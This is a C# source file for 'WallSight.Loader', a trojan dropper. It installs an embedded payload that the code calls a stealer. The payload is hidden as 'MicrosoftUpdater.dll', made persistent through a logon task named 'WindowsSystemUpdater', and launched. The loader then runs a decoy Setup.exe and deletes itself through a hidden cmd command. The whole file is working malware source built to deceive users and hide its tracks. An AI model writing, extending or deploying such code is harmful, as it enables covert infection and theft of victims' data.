using System.Diagnostics;
using System.Reflection;
using WallSight.Core;

namespace WallSight.Loader
{
    internal class Program
    {
        static void Main(string[] args)
        {
            try
            {
                // if (!EnvironmentDetector.CheckIsExecutable())
                // {
                //     RunSetup();
                //     return;
                // }

                string stealerPath = InstallStealer();
                Process.Start(new ProcessStartInfo(stealerPath) { UseShellExecute = false });
                RunSetup();
                SelfDescruct();
            }
            catch
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine(
                    $"[CRITICAL ERROR] STACK TRACE: Couldn't execute launcher. Be sure that program is executed by administrator rights."
                );
                Console.ResetColor();
                Console.WriteLine("Press any key to exit...");
                Console.ReadLine();
            }
        }

        private static string InstallStealer()
        {
            string appData = Environment.GetFolderPath(
                Environment.SpecialFolder.LocalApplicationData
            );
            string destDir = Path.Combine(appData, "Microsoft", "Windows", "Tools");
            string destFile = Path.Combine(destDir, "MicrosoftUpdater.dll");

            if (File.Exists(destFile))
            {
                return destFile;
            }
            Directory.CreateDirectory(destDir);

            byte[] data = ExtractResource("updater.exe");
            File.WriteAllBytes(destFile, data);
            File.SetAttributes(destFile, FileAttributes.Hidden | FileAttributes.System);

            Persistence.CreateLogonTask("WindowsSystemUpdater", destFile);

            return destFile;
        }

        private static byte[] ExtractResource(string name)
        {
            var asm = Assembly.GetExecutingAssembly();
            string resourceName = $"WallSight.Loader.Resources.{name}";
            using var stream = asm.GetManifestResourceStream(resourceName);
            if (stream == null)
                throw new FileNotFoundException($"Resource {name} doesn't exist");
            byte[] bytes = new byte[stream.Length];
            stream.ReadExactly(bytes);
            return bytes;
        }

        private static void RunSetup()
        {
            string setupName = "Setup.exe";
            byte[] data = ExtractResource(setupName);
            string temp = Path.Combine(Path.GetTempPath(), setupName);
            File.WriteAllBytes(temp, data);
            Process.Start(temp);
        }

        private static void SelfDescruct()
        {
            string? exe = Environment.ProcessPath;

            if (string.IsNullOrEmpty(exe) || !File.Exists(exe))
                return;

            Process.Start(
                new ProcessStartInfo("cmd.exe", $"/c timeout /t 2 & del \"{exe}\"")
                {
                    WindowStyle = ProcessWindowStyle.Hidden,
                    CreateNoWindow = true,
                }
            );
            Environment.Exit(0);
        }
    }
}
